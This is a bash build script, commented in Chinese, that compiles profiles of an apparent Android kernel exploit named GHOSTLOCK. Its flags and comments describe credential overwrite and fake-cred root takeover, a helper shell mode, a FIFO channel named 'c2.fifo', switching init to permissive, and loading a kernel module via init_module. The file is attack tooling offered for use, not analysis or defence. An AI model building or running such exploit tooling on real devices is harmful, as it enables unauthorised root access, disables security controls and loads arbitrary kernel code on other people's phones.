#!/usr/bin/env bash
# 固定 profile 构建：避免每次手打 DEFS 漏宏（GHOSTLOCK_PMEXEC 就是这么漏掉的）
#
# 用法：
#   bash scripts/buildprof.sh p0          # 1 轮：只做 cred 接管
#   bash scripts/buildprof.sh p1          # 4 轮 PMAP，不 fork
#   bash scripts/buildprof.sh p2          # 4 轮 + helper + FIFO 通道
#   bash scripts/buildprof.sh p3          # p2 + [sp] 探针（只在本机排查时用）
#   bash scripts/buildprof.sh ld          # MODLOAD：cred → BTK 交换 → BTK 恢复（3 轮）
#
# 可选：第二个参数=源码（默认 exploit.c），第三个=a64|arm（默认 a64）
set -euo pipefail
ROOT=$(cd "$(dirname "$0")/.." && pwd)
P=${1:?用法: $0 p0|p1|p2|p3|ld [src.c] [a64|arm]}
SRC=${2:-exploit.c}
ARCH=${3:-a64}

# 已验证的公共配方（HANDOFF §14.3）；PMEXEC 已不需要：常驻 hold 现在跟着 PMAP 默认开
BASE0="-DGHOSTLOCK_SMSG -DGHOSTLOCK_CREDWRITE -DGHOSTLOCK_MAIN_FIRE \
 -DGHOSTLOCK_PPOLL_HOLD -DGHOSTLOCK_PAGE_OWNER -DGHOSTLOCK_ROOTPTR \
 -DGHOSTLOCK_FAKECRED -DGHOSTLOCK_TARGET=0x1 -DTIMEOUT_SEC=1"
BASE="$BASE0 -DGHOSTLOCK_PMAP -DGHOSTLOCK_PMQUICK"
PBASE="$BASE"

case "$P" in
  p0) NAME=gl-p0; EXTRA="-DGHOSTLOCK_PMMAX=0" ;;
  p1) NAME=gl-p1; EXTRA="" ;;
  p2) NAME=gl-p2; EXTRA="-DGHOSTLOCK_PMSHELL" ;;
  p2c) NAME=gl-p2c; EXTRA="-DGHOSTLOCK_PMSHELL -DGHOSTLOCK_CHAN=\"/data/local/tmp/c2.fifo\"" ;;
  pt)  NAME=gl-pt;  EXTRA="-DGHOSTLOCK_PMAP_TYPE=1177" ;;   # 权限受控实验：目标换成 shell(1177)
  p3) NAME=gl-p3; EXTRA="-DGHOSTLOCK_PMSHELL -DGHOSTLOCK_PROBES" ;;
  o7) NAME=gl-o7; EXTRA="-DGHOSTLOCK_PMMAX=0 -DGHOSTLOCK_ORACLE7" ;;
  p0s) NAME=gl-p0s; EXTRA="-DGHOSTLOCK_PMMAX=0 -DGHOSTLOCK_INITCRED_STATIC" ;;
  ld) NAME=gl-load; EXTRA="-DGHOSTLOCK_MODLOAD" ;;   # PMAP(init permissive) + BTK 交换 + init_module 加载
  *)  echo "未知 profile: $P（只支持 p0/p1/p2/p3/p2c/pt/o7/p0s/ld）" >&2; exit 1 ;;
esac

LOG="/data/local/tmp/$NAME.log"
cd "$ROOT"
DEFS="$PBASE $EXTRA -DGHOSTLOCK_LOG_FILE=\"$LOG\"" OUTNAME="$NAME" \
  bash build.sh "$SRC" "$ARCH"
echo "profile=$P  out=build/$NAME-$ARCH.so  log=$LOG"
